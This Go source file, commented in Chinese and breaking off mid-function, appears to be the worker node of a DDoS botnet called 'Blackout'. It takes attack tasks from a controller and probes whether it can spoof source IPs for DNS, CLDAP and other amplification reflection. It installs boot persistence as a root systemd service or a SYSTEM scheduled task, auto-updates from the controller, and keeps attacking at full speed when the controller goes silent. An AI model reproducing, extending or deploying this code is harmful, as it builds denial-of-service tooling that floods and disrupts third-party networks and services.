package worker

import (
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"blackout/internal/attack"
	pb "blackout/internal/proto"

	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/credentials/insecure"
	"google.golang.org/grpc/keepalive"
	"google.golang.org/grpc/metadata"
)

type Worker struct {
	id         string
	assignedID string
	controller string
	httpPort   string
	authToken  string
	// configMu 保护 assignedID/controller/authToken 的跨 goroutine 访问：
	// 主循环写（register/handleReconfigure），stats 流/更新 goroutine 读。
	// 避免 Go race detector 报数据竞争（撕裂读/陈旧值）。
	configMu         sync.RWMutex
	conn             *grpc.ClientConn
	client           pb.NodeServiceClient
	tasksMu          sync.Mutex
	activeTasks      map[string]*attack.AttackSession
	activeComboTasks map[string]*attack.ComboSession
	isWindows        bool
	canSpoofIP       atomic.Bool
	// spoofProbed 是否已获得可靠的伪造能力探测结果（含缓存命中）。
	// 周期维护协程据此决定：未探测 → 重试探测；已探测 → 周期上报状态。
	spoofProbed atomic.Int32
	// spoofProbeRunning 防止探测维护协程重入（探测最长约 10s）
	spoofProbeRunning atomic.Int32
	// spoofResultCh 探测结果回传通道：探测协程只做网络 IO，
	// 结果经通道在主循环应用（canSpoofIP/localPool 只能由主循环写，避免竞争）
	spoofResultCh        chan spoofProbeResult
	proxySource          string
	maxBWMbps            int
	heartbeatFailStreak  int32
	lastHeartbeatLatency int64
	statsIntervalMs      int32
	// useTLS 为 true 表示 gRPC 连接使用了 TLS，HTTP 轮询也使用 https://。
	useTLS         bool
	allowPlaintext bool
	controllerTLS  *tls.Config
	controllerCA   string
	controllerPin  string
	ctrlHTTPClient *http.Client
	// degraded 为 1 表示因心跳失败正处于熔断降级状态。
	// 此期间 autoTuneThreads 不得改动全局带宽限速器，避免覆盖熔断降级设置。
	degraded int32

	// 反射器池缓存：按 poolID 分槽（"" = 全池）。
	// 单槽缓存会被跨池污染——combo 子攻击依次拉 vse/dns/cldap，
	// 后一个池会读到前一个池的列表（放大类型与目标池不匹配）。
	reflectorCache     map[string][]string
	reflectorVersions  map[string]string    // poolID → 服务端版本号，用于缓存失效判断
	reflectorLastFetch map[string]time.Time // poolID → 上次拉取时间
	reflectorMu        sync.Mutex

	lastCPUPercent int32
	lastMemoryMB   int64
	activeThreads  int32

	// 本地反射器池
	localPool      *LocalReflectorPool
	workerLocation string
	useLocalPool   bool

	// 云更新：当前二进制版本标识（启动时计算一次）
	selfVersion string

	// autoTune 状态：autoTuneFactor=当前带宽因子（1.0=满速，仅降到刚好不超 CPU 上限）；
	// lowCPUCounter=低负载连续次数（回升时确认稳定用）
	autoTuneFactor float64
	lowCPUCounter  int

	// 熔断恢复状态（主循环单 goroutine 使用，无需锁）
	// recoveryStep: 0=未恢复, 1=50%, 2=75%, 3=100%；每档需连续 2 次成功心跳
	recoveryStep    int
	recoveryOkCount int
	// disconnectStart: 断连开始时刻；longDisconnect: 已进入长断连解限状态（>60s）
	disconnectStart time.Time
	longDisconnect  bool
}

// autoTune 参数：CPU 硬上限 90%；超出部分按比例降带宽（每超 1% 降 5%），
// 不再一刀切固定 80%，避免浪费性能。低负载（<60%）持续 45s 后每次回升 0.1。
const (
	autoTuneTargetCPU  = 90
	autoTuneRecoverCPU = 60
	autoTuneMinFactor  = 0.5
)

func New(id, controllerAddr, authToken, proxySource string, maxBWMbps int) *Worker {
	w := &Worker{
		id:                 id,
		controller:         controllerAddr,
		httpPort:           "8080",
		authToken:          authToken,
		proxySource:        proxySource,
		maxBWMbps:          maxBWMbps,
		activeTasks:        make(map[string]*attack.AttackSession),
		activeComboTasks:   make(map[string]*attack.ComboSession),
		isWindows:          runtime.GOOS == "windows",
		statsIntervalMs:    500,
		useLocalPool:       false,
		spoofResultCh:      make(chan spoofProbeResult, 1),
		autoTuneFactor:     1.0,
		reflectorCache:     make(map[string][]string),
		reflectorVersions:  make(map[string]string),
		reflectorLastFetch: make(map[string]time.Time),
		selfVersion:        computeSelfVersion(),
		controllerTLS:      &tls.Config{MinVersion: tls.VersionTLS12},
		ctrlHTTPClient:     &http.Client{Timeout: 10 * time.Second},
	}

	if maxBWMbps > 0 {
		maxBps := int64(maxBWMbps) * 125000
		attack.SetGlobalRateLimiter(0, maxBps)
		log.Printf("[bw] global bandwidth limit set: %d Mbps (%s Bps)", maxBWMbps, formatBps(maxBps))
	}

	return w
}

// ConfigureTransport uses system roots by default, or an explicitly supplied CA.
// Plaintext is opt-in and never an automatic fallback from a TLS error.
func (w *Worker) ConfigureTransport(caFile string, allowPlaintext bool, pins ...string) error {
	pin := ""
	if len(pins) > 0 {
		pin = strings.ToLower(strings.TrimSpace(pins[0]))
	}
	if pin != "" {
		decoded, err := hex.DecodeString(pin)
		if err != nil || len(decoded) != sha256.Size {
			return fmt.Errorf("controller-cert-sha256 must be a 64-digit hex string")
		}
	}
	if allowPlaintext && pin != "" {
		return fmt.Errorf("certificate pin and plaintext cannot be combined")
	}
	if caFile != "" && allowPlaintext {
		return fmt.Errorf("controller-ca and allow-plaintext cannot be combined")
	}
	if caFile != "" && pin != "" {
		return fmt.Errorf("controller-ca and controller-cert-sha256 cannot be combined")
	}
	config := &tls.Config{MinVersion: tls.VersionTLS12}
	if caFile != "" {
		pem, err := os.ReadFile(caFile)
		if err != nil {
			return err
		}
		roots, err := x509.SystemCertPool()
		if err != nil {
			return err
		}
		if !roots.AppendCertsFromPEM(pem) {
			return fmt.Errorf("controller-ca contains no valid certificates")
		}
		config.RootCAs = roots
	}
	if pin != "" {
		// Validate the address early (gRPC needs host:port), but deliberately do
		// NOT capture the host here: an environment migration changes
		// w.controller at runtime, and a captured host would keep verifying the
		// old controller name (and would race with setReconfigure). The verifier
		// uses tls.ConnectionState.ServerName, which the gRPC credentials and
		// http.Transport both set from the address actually dialed.
		if _, _, err := net.SplitHostPort(w.controller); err != nil {
			return fmt.Errorf("invalid controller address: %w", err)
		}
		config.InsecureSkipVerify = true // Pin verifier below checks certificate, hostname and expiry.
		config.VerifyConnection = verifyPinnedController(pin)
	}
	w.controllerTLS = config
	w.controllerPin = pin
	w.controllerCA = caFile
	w.allowPlaintext = allowPlaintext
	w.ctrlHTTPClient = &http.Client{Timeout: 10 * time.Second,
		Transport: &http.Transport{TLSClientConfig: config.Clone()}}
	return nil
}

// transportArgs 返回需要写入开机自启配置的传输参数（迁移/安装时复用）。
func (w *Worker) transportArgs() []string {
	if w.allowPlaintext {
		return []string{"-allow-plaintext"}
	}
	args := []string{}
	if w.controllerCA != "" {
		args = append(args, "-controller-ca", w.controllerCA)
	}
	if w.controllerPin != "" {
		args = append(args, "-controller-cert-sha256", w.controllerPin)
	}
	return args
}

// verifyPinnedController 返回证书固定（pin）模式的 TLS 校验器：
// 叶证书指纹必须与固定值一致、必须在有效期内，并且必须匹配**实际拨号的**
// 服务端名称。
//
// 服务端名称取自 tls.ConnectionState.ServerName 而不是在配置时捕获——环境迁移
// 会运行时替换 w.controller，捕获的旧 host 会让迁移后的新控制端永远校验失败，
// 并且与 setReconfigure 并发读写 w.controller 构成数据竞争。
// 少数场景 ServerName 为空（如未提供 SNI）时只校验证书指纹与有效期：
// pin 本身已经唯一绑定该证书。
func verifyPinnedController(pin string) func(tls.ConnectionState) error {
	return func(state tls.ConnectionState) error {
		if len(state.PeerCertificates) == 0 {
			return fmt.Errorf("controller TLS certificate missing")
		}
		cert := state.PeerCertificates[0]
		if state.ServerName != "" {
			if err := cert.VerifyHostname(state.ServerName); err != nil {
				return err
			}
		}
		if now := time.Now(); now.Before(cert.NotBefore) || now.After(cert.NotAfter) {
			return fmt.Errorf("controller TLS certificate expired or not yet valid")
		}
		sum := sha256.Sum256(cert.Raw)
		if hex.EncodeToString(sum[:]) != pin {
			return fmt.Errorf("controller TLS certificate fingerprint mismatch")
		}
		return nil
	}
}

// SetHTTPPort 设置 Controller 的 HTTP 端口（dashboard/API），
// 未设置时默认 8080。仅当 Controller 使用非默认 HTTP 端口时需要。
func (w *Worker) SetHTTPPort(port string) {
	if port != "" {
		w.httpPort = port
	}
}

// EnableLocalPool 启用本地反射器池
func (w *Worker) EnableLocalPool(location string) error {
	w.workerLocation = location
	w.useLocalPool = true

	dbPath := "data/worker_local_pool.db"
	os.MkdirAll("data", 0755)

	pool, err := NewLocalReflectorPool(dbPath, location, "http://"+w.controller, w.authToken)
	if err != nil {
		return fmt.Errorf("init local pool: %w", err)
	}

	w.localPool = pool
	log.Printf("[worker] local pool enabled: location=%s", location)
	return nil
}

// getConfig 原子读取 controller/authToken/assignedID（跨 goroutine 安全）
func (w *Worker) getConfig() (controller, authToken, assignedID string) {
	w.configMu.RLock()
	defer w.configMu.RUnlock()
	return w.controller, w.authToken, w.assignedID
}

// setAssignedID 主循环写 assignedID（注册/重注册后）
func (w *Worker) setAssignedID(id string) {
	w.configMu.Lock()
	w.assignedID = id
	w.configMu.Unlock()
}

// setReconfigure 主循环写 controller/authToken（环境迁移）
func (w *Worker) setReconfigure(controller, token string) {
	w.configMu.Lock()
	w.controller = controller
	w.authToken = token
	w.configMu.Unlock()
}

// controllerHost 提取 Controller 主机名（支持 [IPv6]:port 形式）
func (w *Worker) controllerHost() string {
	controller, _, _ := w.getConfig()
	if host, _, err := net.SplitHostPort(controller); err == nil {
		return host
	}
	return controller
}

// ctrlBaseURL 返回 Controller 的 HTTP 基础 URL，自动选择 http/https
func (w *Worker) ctrlBaseURL() string {
	scheme := "http"
	if w.useTLS {
		scheme = "https"
	}
	return fmt.Sprintf("%s://%s:%s", scheme, w.controllerHost(), w.httpPort)
}

func IsRoot() bool {
	switch runtime.GOOS {
	case "windows":
		_, err := os.Open("\\\\.\\PHYSICALDRIVE0")
		return err == nil
	default:
		return os.Geteuid() == 0
	}
}

func GetWANIP() (string, error) {
	client := &http.Client{Timeout: 5 * time.Second}
	resp, err := client.Get("https://api.ip.cc/")
	if err != nil {
		resp, err = client.Get("https://api.ipify.org")
		if err != nil {
			resp, err = client.Get("https://ifconfig.me/ip")
			if err != nil {
				return "", fmt.Errorf("failed to get WAN IP")
			}
		}
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 2000))
	raw := strings.TrimSpace(string(body))

	var jsonResp struct {
		IP string `json:"ip"`
	}
	if err := json.Unmarshal([]byte(raw), &jsonResp); err == nil && jsonResp.IP != "" {
		return jsonResp.IP, nil
	}

	ip := strings.TrimSpace(raw)
	if ip == "" {
		return "", fmt.Errorf("empty IP response")
	}
	return ip, nil
}

func IsWindows() bool {
	return runtime.GOOS == "windows"
}

func InstallAutoStart(controllerAddr, token string) error {
	return InstallAutoStartHTTP(controllerAddr, token, "8080")
}

// workerConfFile 迁移持久化配置：worker 重启后无需再带 -c/-token 参数，
// 从该文件恢复连接目标（reconfigure 时由 worker 自己更新）。
const workerConfFile = "data/worker.conf"

type workerConf struct {
	Controller string `json:"controller"`
	Token      string `json:"token"`
	HTTPPort   string `json:"http_port"`
}

// LoadWorkerConf 读取持久化配置（不存在或损坏返回 ok=false）
func LoadWorkerConf() (workerConf, bool) {
	data, err := os.ReadFile(workerConfFile)
	if err != nil {
		return workerConf{}, false
	}
	var c workerConf
	if json.Unmarshal(data, &c) != nil || c.Controller == "" || c.Token == "" {
		return workerConf{}, false
	}
	return c, true
}

func saveWorkerConf(c workerConf) error {
	os.MkdirAll("data", 0755)
	data, _ := json.Marshal(c)
	return os.WriteFile(workerConfFile, data, 0600)
}

// writeAutoStartConfig 写入开机自启配置（systemd unit / Windows 计划任务），
// 不启动服务。InstallAutoStartHTTP 与迁移 reconfigure 共用。
func writeAutoStartConfig(controllerAddr, token, httpPort string, transportArgs ...string) error {
	exe, err := os.Executable()
	if err != nil {
		return fmt.Errorf("get executable path: %w", err)
	}
	exe, _ = filepath.Abs(exe)
	transport := ""
	if len(transportArgs) > 0 {
		transport = " " + strings.Join(transportArgs, " ")
	}

	switch runtime.GOOS {
	case "linux":
		service := fmt.Sprintf(`[Unit]
Description=Blackout Worker
After=network.target

[Service]
Type=simple
User=root
ExecStart=%s -c %s -token %s -http-port %s%s
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
`, exe, controllerAddr, token, httpPort, transport)

		// 0600：systemd unit 内含 token，其他用户不应可读
		if err := os.WriteFile("/etc/systemd/system/blackout-worker.service", []byte(service), 0600); err != nil {
			return fmt.Errorf("write service file: %v (are you root?)", err)
		}
		exec.Command("systemctl", "daemon-reload").Run()
		exec.Command("systemctl", "enable", "blackout-worker").Run()
		return nil

	case "windows":
		taskName := "BlackoutWorker"
		// 直接 exec.Command 传参：Go 自动做 Windows 命令行转义（含空格路径
		// 自动加引号、引号嵌套正确编码）。此前用 cmd /c + \" 转义是错的——
		// cmd.exe 不识别反斜杠转义，/tr 参数被引号配对拆碎，任务创建失败。
		taskRun := fmt.Sprintf(`"%s" -c %s -token %s -http-port %s%s`, exe, controllerAddr, token, httpPort, transport)
		output, err := exec.Command("schtasks",
			"/create", "/tn", taskName,
			"/tr", taskRun,
			"/sc", "onstart", "/ru", "SYSTEM", "/f",
		).CombinedOutput()
		if err != nil {
			return fmt.Errorf("schtasks failed: %s: %w", string(output), err)
		}
		return nil

	default:
		return fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}
}

func InstallAutoStartHTTP(controllerAddr, token, httpPort string, transportArgs ...string) error {
	if err := writeAutoStartConfig(controllerAddr, token, httpPort, transportArgs...); err != nil {
		return err
	}

	switch runtime.GOOS {
	case "linux":
		// 安装后立即启动：否则 worker 进程在 -install 分支直接退出，
		// 服务处于 enabled 但 inactive 状态，节点不会上线
		if out, err := exec.Command("systemctl", "start", "blackout-worker").CombinedOutput(); err != nil {
			log.Printf("[install] systemctl start failed: %v (%s)", err, string(out))
		} else {
			log.Println("[install] systemd service started")
		}
		log.Println("[install] systemd service created and enabled")
		return nil

	case "windows":
		taskName := "BlackoutWorker"
		// 安装后立即启动任务，节点立刻上线（开机自启依然生效）
		if out, err := exec.Command("schtasks", "/run", "/tn", taskName).CombinedOutput(); err != nil {
			log.Printf("[install] schtasks /run failed: %v (%s)", err, string(out))
		} else {
			log.Println("[install] Windows scheduled task started")
		}
		log.Println("[install] Windows scheduled task created")
		return nil

	default:
		return fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}
}

func (w *Worker) Connect() error {
	// TLS 握手在这里完成证书验证；失败不能自动降级成明文。
	tlsEnabled := !w.allowPlaintext
	if tlsEnabled {
		if err := probeControllerTLS(w.controller, w.controllerTLS); err != nil {
			return fmt.Errorf("controller TLS verification failed: %w", err)
		}
	}

	// keepalive 参数说明：攻击中网卡可能被占满，TCP 保活 ACK 排队会超过 5s。
	// Time 15s / Timeout 10s：给满载链路留足排队余量，避免误判连接死亡
	// 拆掉整个 gRPC 连接（连接重建期间心跳/统计/派发全部中断）。
	keepaliveParams := grpc.WithKeepaliveParams(keepalive.ClientParameters{
		Time:                15 * time.Second,
		Timeout:             10 * time.Second,
		PermitWithoutStream: true,
	})

	var conn *grpc.ClientConn
	var err error
	if tlsEnabled {
		conn, err = grpc.NewClient(w.controller,
			grpc.WithTransportCredentials(credentials.NewTLS(w.controllerTLS.Clone())),
			keepaliveParams,
		)
	} else {
		conn, err = grpc.NewClient(w.controller,
			grpc.WithTransportCredentials(insecure.NewCredentials()),
			keepaliveParams,
		)
	}
	if err != nil {
		return fmt.Errorf("connect: %w", err)
	}

	w.conn = conn
	w.client = pb.NewNodeServiceClient(conn)
	w.useTLS = tlsEnabled
	if tlsEnabled {
		log.Printf("[grpc] controller TLS certificate verified")
	} else {
		log.Printf("[grpc] connected without TLS (explicitly enabled)")
	}
	return nil
}

// probeControllerTLS verifies the controller before creating the lazy gRPC client.
func probeControllerTLS(addr string, config *tls.Config) error {
	conn, err := net.DialTimeout("tcp", addr, 5*time.Second)
	if err != nil {
		return err
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	host, _, err := net.SplitHostPort(addr)
	if err != nil {
		return err
	}
	probe := config.Clone()
	probe.ServerName = host
	tlsConn := tls.Client(conn, probe)
	return tlsConn.Handshake()
}

func (w *Worker) Run(ctx context.Context) error {
	if !IsRoot() {
		log.Printf("[!] WARNING: not running as root/admin.")
		log.Printf("[!] IP spoofing unavailable. Network performance may be limited.")
	}
	if w.isWindows {
		log.Printf("[os] Windows detected - IP spoofing NOT available")
	} else {
		log.Printf("[os] Linux detected - IP spoofing available (requires root)")
	}

	autoBW := detectBandwidthMbps()
	if w.maxBWMbps > 0 {
		log.Printf("[bw] using configured limit: %d Mbps", w.maxBWMbps)
	} else if autoBW > 0 {
		w.maxBWMbps = autoBW
		maxBps := int64(autoBW) * 125000
		attack.SetGlobalRateLimiter(0, maxBps)
		log.Printf("[bw] auto-detected: %d Mbps, limit set to %d Mbps", autoBW, autoBW)
	} else {
		log.Printf("[bw] no bandwidth limit detected - running UNLIMITED")
		log.Printf("[bw] auto-tune disabled (CPU-based scaling requires bandwidth limit)")
	}

	// 反射器攻击必须伪造源 IP（否则放大响应打回 worker 自身，反射器毫无意义）。
	// 平台级预判：Windows / 非 root / 编译平台不支持 → 本地反射器池
	// 拉取与测试纯属浪费，直接跳过启动。
	platformSpoofOK := !w.isWindows && IsRoot() && attack.SupportsSpoofing()

	w.fetchProxy()

	// DNS 放大域名同样只用于反射攻击：平台级不支持伪造时跳过拉取
	if platformSpoofOK {
		w.fetchDNSAmp()
	}

	// 启动本地池（如果已启用）
	if w.useLocalPool && w.localPool != nil {
		if platformSpoofOK {
			w.localPool.UpdateControllerURL(w.ctrlBaseURL())
			w.localPool.client = w.ctrlHTTPClient
			if err := w.localPool.Start(); err != nil {
				log.Printf("[worker] local pool start failed: %v", err)
			}
			defer func() {
				if w.localPool != nil {
					w.localPool.Stop()
				}
			}()
		} else {
			log.Printf("[worker] local pool skipped: IP spoofing unavailable on this platform")
			log.Printf("[worker] reflector attacks will fallback to UDP")
			w.localPool = nil
			w.useLocalPool = false
		}
	}

	if err := w.register(); err != nil {
		return fmt.Errorf("register: %w", err)
	}
	defer w.deregister()

	// 探测 IP 伪造能力（在注册之后执行：probe 上报的 worker_id 用最终
	// assignedID，避免注册时 ID 冲突重分配导致 spoof 标签打到错误节点）。
	//
	// 平台/权限前置判断：Windows / 非 root / 编译平台无 raw socket 是
	// **确定性不支持**——直接标记测试完成并上报（definitive，Controller
	// 不写持久化缓存），节点立即显示"不支持"而不是永远卡在"检测中"。
	// 此前这些分支走 probeIPSpoofing 返回"不可靠"导致每 60s 无限重试。
	if w.isWindows || !attack.SupportsSpoofing() || !IsRoot() {
		w.canSpoofIP.Store(false)
		w.spoofProbed.Store(1)
		w.reportSpoofStatusValue(false, true)
		log.Printf("[spoof-probe] definitive: cannot spoof on this platform/privileges, marked tested")
	} else {
		// 顺序：Controller 缓存（按 IP 持久化，同 IP 重上线直接打标签）→
		// 本地 SQLite 缓存 → 真实探测
		if ctrlCached, found := w.queryControllerSpoofCache(); found {
			w.canSpoofIP.Store(ctrlCached)
			w.spoofProbed.Store(1)
			log.Printf("[spoof-probe] loaded controller cache: can_spoof=%v (IP-based, no probe needed)", ctrlCached)
		} else if w.localPool != nil {
			// 优先使用本地缓存（TTL: spoofCapabilityTTL）
			cached, testedAt, err := w.loadSpoofCapability()
			if err == nil && time.Since(testedAt) < spoofCapabilityTTL {
				w.canSpoofIP.Store(cached)
				w.spoofProbed.Store(1)
				log.Printf("[spoof-probe] loaded cached result: can_spoof=%v (tested %s ago)",
					cached, time.Since(testedAt).Round(time.Minute))
				// 缓存结果也上报（如 Controller 重启后节点状态被重置）
				w.reportSpoofStatus()
			} else {
				// 无缓存、过期或读取失败，执行探测
				log.Printf("[spoof-probe] no valid cache (err=%v), probing...", err)
				result, reliable := w.probeIPSpoofing()

				if reliable {
					// 探测完整执行：结果可信，落盘缓存
					w.canSpoofIP.Store(result)
					w.spoofProbed.Store(1)
					if err := w.saveSpoofCapability(result); err != nil {
						log.Printf("[spoof-probe] failed to save result: %v", err)
					}
					w.reportSpoofStatus()
				} else if err == nil {
					// 探测不可靠（网络抖动/Controller 不可达）但存在过期缓存：
					// 保守沿用旧值，避免一次抖动永久误关 IP 伪造
					w.canSpoofIP.Store(cached)
					w.spoofProbed.Store(1)
					log.Printf("[spoof-probe] probe unreliable, keeping cached value: can_spoof=%v", cached)
					w.reportSpoofStatus()
				} else {
					// 无任何历史数据且探测不可靠：不急于上报 false（会把
					// 可能支持伪造的节点误标为不支持），保持"待检测"，
					// 由周期维护协程重试探测直到得到可靠结果。
					log.Printf("[spoof-probe] no cache and probe unreliable, will retry periodically")
				}
			}
		} else {
			// 未启用本地池：仅做内存探测，不落盘
			log.Printf("[spoof-probe] no local pool, probing in-memory...")
			result, reliable := w.probeIPSpoofing()
			w.canSpoofIP.Store(result)
			if reliable {
				w.spoofProbed.Store(1)
				w.reportSpoofStatus()
			} else {
				// 同上：探测不可靠保持"待检测"，由周期维护协程重试
				log.Printf("[spoof-probe] probe unreliable, will retry periodically")
			}
		}
	}

	// 探测最终确认：即使平台支持（root+Linux），实际网络环境仍可能
	// 禁止伪造（如 VPS/云主机）。此时反射器池依然毫无意义，停止本地池
	// 并清除引用，避免后续拉取/重测反射器白白消耗带宽与 CPU。
	// 仅在已有可靠结果时才停池：不可靠探测（w.spoofProbed=0）不停，
	// 否则启动瞬间网络抖动会误杀本地池，且重试探测成功也无法恢复。
	if w.spoofProbed.Load() == 1 && !w.canSpoofIP.Load() && w.localPool != nil {
		log.Printf("[worker] IP spoofing confirmed unavailable — stopping local reflector pool")
		w.localPool.Stop()
		w.localPool = nil
		w.useLocalPool = false
	}

	ticker := time.NewTicker(3 * time.Second)
	defer ticker.Stop()

	// 云更新检查：每 60s 轮询 Controller 目标版本，有新版本自动下载替换重启。
	// 延迟 10s 首次检查（让注册/配置先就绪），攻击中也能更新（下载走独立连接）。
	// 注意：checkUpdate 是同步 HTTP 调用（可能耗时数秒），必须跑在独立协程，
	// 与心跳同循环串行执行会在网络抖动时阻塞心跳导致 Controller 误判离线。
	go func() {
		timer := time.NewTimer(10 * time.Second)
		defer timer.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-timer.C:
				w.checkUpdate()
				timer.Reset(updateCheckEvery)
			}
		}
	}()

	// 攻击启动后延迟 30 秒再开始自动调优，让系统稳定
	autoTuneTicker := time.NewTicker(15 * time.Second)
	defer autoTuneTicker.Stop()
	autoTuneTicker.Stop() // 初始禁用
	autoTuneEnabled := false

	recoveryTicker := time.NewTicker(10 * time.Second)
	defer recoveryTicker.Stop()
	recoveryTicker.Stop()

	// spoof 能力维护：每 60s 重试未完成的探测 / 周期上报状态。
	// 在独立 goroutine 执行（探测最长 ~10s），不阻塞心跳主循环。
	spoofTicker := time.NewTicker(60 * time.Second)
	defer spoofTicker.Stop()

	inRecovery := false
	startupStabilized := false
	startupTimer := time.NewTimer(30 * time.Second)
	defer startupTimer.Stop()

	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-startupTimer.C:
			if !startupStabilized {
				startupStabilized = true
				if w.maxBWMbps > 0 {
					autoTuneTicker.Reset(15 * time.Second)
					autoTuneEnabled = true
					log.Printf("[autotune] startup stabilized, auto-tune enabled")
				}
			}
		case <-autoTuneTicker.C:
			if autoTuneEnabled {
				w.autoTuneThreads()
			}
		case <-spoofTicker.C:
			go w.spoofProbeMaintenance()
		case r := <-w.spoofResultCh:
			// 探测结果在主循环应用：canSpoofIP/localPool 只由主循环写，
			// 与任务派发路径（safeStartTask 读 canSpoofIP）无竞争
			w.applySpoofProbeResult(r)
		case <-ticker.C:
			start := time.Now()
			err := w.heartbeat()
			latency := time.Since(start).Milliseconds()
			atomic.StoreInt64(&w.lastHeartbeatLatency, latency)

			if err != nil {
				fails := atomic.AddInt32(&w.heartbeatFailStreak, 1)
				log.Printf("[worker] heartbeat error (streak=%d): %v", fails, err)

				// 渐进恢复被打断：清零当前档的确认计数
				w.recoveryOkCount = 0

				// 攻击中：带宽被攻击流量打满是正常现象，心跳失败不代表
				// Controller 失联。此时绝不降带宽/停攻击，也不强制重连
				// （重连会拆掉同连接上的 stats 流，导致全程无统计）——
				// 否则攻击刚开打就被熔断限到 0.1Mbps，看起来像"摸鱼"。
				if w.hasActiveTask() {
					if w.disconnectStart.IsZero() {
						w.disconnectStart = time.Now()
					}
					// 仍保留长断连解限：Controller 真失联 >60s 时让本地池全速
					if !w.longDisconnect && time.Since(w.disconnectStart) > 60*time.Second {
						w.longDisconnect = true
						w.recoveryStep = 0
						attack.SetGlobalRateLimiter(0, 0)
						log.Printf("[worker] controller unreachable > 60s during attack — lifting bandwidth limit (local pool attacks at full speed)")
					}
					continue // 攻击中不做熔断降级、不进入恢复流程
				}

				// 连续失败说明当前连接可能已坏死：gRPC 内部退避重连太慢
				// （最长可退避到 2 分钟），主动重置退避+立即重连，
				// 否则 15s 级别的 Controller 离线判定早就触发。
				// （仅非攻击态执行：攻击中强制重连会拆掉 stats 流）
				if fails >= 2 && w.conn != nil {
					w.conn.ResetConnectBackoff()
					w.conn.Connect()
				}

				// 长断连检测：controller 失联超过 60s 后，保护控制通道的
				// 意义消失（带宽已被降级），解除限速让本地反射池全速攻击
				if w.disconnectStart.IsZero() {
					w.disconnectStart = time.Now()
				}
				if !w.longDisconnect && time.Since(w.disconnectStart) > 60*time.Second {
					w.longDisconnect = true
					w.recoveryStep = 0
					attack.SetGlobalRateLimiter(0, 0) // 不限流
					log.Printf("[worker] controller unreachable > 60s — lifting bandwidth limit (local pool attacks at full speed)")
				} else if !w.longDisconnect && w.isConnectionError(err) {
					w.handleHeartbeatFailure(int(fails))
				}

				if !inRecovery {
					inRecovery = true
					recoveryTicker.Reset(10 * time.Second)
				}
			} else {
				// 断连结束：清除长断连状态并直接回到满速（此前已全速攻击，无需渐进）
				w.disconnectStart = time.Time{}
				if w.longDisconnect {
					w.longDisconnect = false
					inRecovery = false
					recoveryTicker.Stop()
					atomic.StoreInt32(&w.degraded, 0)
					w.restoreBandwidthLimit()
					log.Printf("[worker] controller reachable again after long disconnect, bandwidth at %d Mbps", w.maxBWMbps)
				}

				if atomic.LoadInt32(&w.heartbeatFailStreak) > 0 {
					log.Printf("[worker] heartbeat recovered after %d failures", atomic.LoadInt32(&w.heartbeatFailStreak))
				}
				atomic.StoreInt32(&w.heartbeatFailStreak, 0)

				if inRecovery && atomic.LoadInt32(&w.degraded) == 1 {
					// 渐进恢复：每档连续 2 次成功心跳后升一档（50% → 75% → 100%），
					// 避免恢复瞬间流量突变。degraded==1 门控：仅当确实发生过
					// 降级（fails>=2）才进入恢复阶梯——单次瞬时抖动（fails==1
					// 仅监控）不得触发任何降速/升档。
					w.recoveryOkCount++
					if w.recoveryOkCount >= 2 {
						w.recoveryOkCount = 0
						w.recoveryStep++
						w.applyRecoveryBandwidth()
						if w.recoveryStep >= 3 {
							inRecovery = false
							recoveryTicker.Stop()
							atomic.StoreInt32(&w.degraded, 0)
							log.Printf("[worker] connection fully restored, bandwidth at %d Mbps", w.maxBWMbps)
						}
					}
				} else if inRecovery && atomic.LoadInt32(&w.degraded) == 0 {
					// 未发生过降级（单次失败即恢复，或无限速节点被应急限速）：
					// 直接复位，不进入恢复阶梯。
					// 必须复位限速——stopAllAttacks 的应急限速（0.1Mbps）在
					// "无限速节点"（maxBWMbps=0，degraded 恒为 0）场景下没有
					// 其他恢复路径，不复位会让节点在一次抖动后永久卡在
					// 12.5KB/s（表现为"任务在跑但面板 PPS≈0"）。
					inRecovery = false
					recoveryTicker.Stop()
					w.restoreBandwidthLimit()
				}
			}
		case <-recoveryTicker.C:
			// 长断连解限后不再紧急停攻击（本地池在全力攻击，停掉反而浪费）
			// 攻击中绝不停止攻击：心跳失败是带宽占满的正常现象，
			// 停掉攻击会让整个节点在任务中"摸鱼"
			if inRecovery && !w.longDisconnect && !w.hasActiveTask() && atomic.LoadInt32(&w.heartbeatFailStreak) >= 3 {
				log.Printf("[worker] CRITICAL: 3+ heartbeat failures, stopping all attacks")
				w.stopAllAttacks()
			}
		}
	}
}

func (w *Worker) isConnectionError(err error) bool {
	msg := err.Error()
	return strings.Contains(msg, "Unavailable") ||
		strings.Contains(msg, "connection") ||
		strings.Contains(msg, "DeadlineExceeded")
}

// applyRecoveryBandwidth 按当前恢复档位设置带宽（50% → 75% → 100%）。
// 每档需连续 2 次成功心跳确认稳定后才升档，防止恢复瞬间流量突变。
func (w *Worker) applyRecoveryBandwidth() {
	switch w.recoveryStep {
	case 1:
		attack.SetGlobalRateLimiter(0, int64(float64(w.maxBWMbps)*125000*0.5))
		log.Printf("[worker] recovery step 1/3: bandwidth at 50%% (%d Mbps)", w.maxBWMbps/2)
	case 2:
		attack.SetGlobalRateLimiter(0, int64(float64(w.maxBWMbps)*125000*0.75))
		log.Printf("[worker] recovery step 2/3: bandwidth at 75%% (%d Mbps)", w.maxBWMbps*3/4)
	case 3:
		attack.SetGlobalRateLimiter(0, int64(w.maxBWMbps)*125000)
	default:
		// 兜底：任何未预期的档位一律恢复到满速，防止带宽永久卡在降级档
		attack.SetGlobalRateLimiter(0, int64(w.maxBWMbps)*125000)
		log.Printf("[worker] recovery: unexpected step %d, bandwidth restored to %d Mbps", w.recoveryStep, w.maxBWMbps)
	}
}

func (w *Worker) handleHeartbeatFailure(fails int) {
	// 未配置带宽上限（maxBWMbps<=0，默认无限速）时不做熔断降级：
	// 心跳失败与攻击流量无关，且无限速节点没有"给控制通道让路"的意义，
	// 降级只会让节点在掉线期间白白损失攻击吞吐。
